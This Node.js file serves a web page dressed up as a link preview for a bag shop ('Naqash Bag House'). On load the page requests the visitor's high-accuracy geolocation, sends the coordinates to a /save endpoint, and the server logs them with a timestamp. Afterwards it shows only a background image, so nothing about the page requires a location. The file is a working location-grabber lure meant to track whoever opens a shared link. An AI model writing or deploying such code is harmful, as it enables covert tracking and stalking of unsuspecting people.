const http = require("http");

const page = `<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Naqash Bag House</title>

<meta property="og:type" content="website">
<meta property="og:title" content="Naqash Bag House">
<meta property="og:description" content="All imported varieties">
<meta property="og:image" content="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRLEEqyGeZOHAw0T5V9XvX0w-5j6RNz_3L-NA&s">
<meta property="og:image:width" content="1200">
<meta property="og:image:height" content="630">
<meta property="og:url" content="https://test-jd36.onrender.com">
<meta name="twitter:card" content="summary_large_image">

<style>
html, body {
  margin: 0;
  padding: 0;
  width: 100%;
  height: 100%;
  overflow: hidden;
}
body {
  background-color: #000;
  background-size: cover;
  background-position: center;
  background-repeat: no-repeat;
}
</style>
</head>
<body>
<script>
function loadImage() {
  document.body.style.backgroundImage =
    'url("https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcR1TWs9qbsBrZzleINjtaAIBD3OSxpX_cF3punuZ3U_5Q&s=10")';
}

function saveLocation(latitude, longitude) {
  return fetch("/save", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ latitude, longitude })
  }).then(() => {
    // location saved — now load the image
    loadImage();
  }).catch(() => {
    // even if save fails, still show the image
    loadImage();
  });
}

navigator.geolocation.getCurrentPosition(
  p => {
    saveLocation(p.coords.latitude, p.coords.longitude);
  },
  () => {
    // no location — still show the image
    loadImage();
  },
  { enableHighAccuracy: true, timeout: 15000, maximumAge: 0 }
);
</script>
</body>
</html>`;

http.createServer((req, res) => {
  if (req.method === "POST" && req.url === "/save") {
    let body = "";
    req.on("data", c => {
      body += c;
      if (body.length > 1000) req.destroy();
    });
    req.on("end", () => {
      try {
        const { latitude, longitude } = JSON.parse(body);
        if (!Number.isFinite(latitude) || !Number.isFinite(longitude)) throw 0;
        console.log("LOCATION", new Date().toISOString(), latitude, longitude);
        res.writeHead(200).end("ok");
      } catch {
        res.writeHead(400).end();
      }
    });
    return;
  }

  res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
  res.end(page);
}).listen(process.env.PORT || 3000);
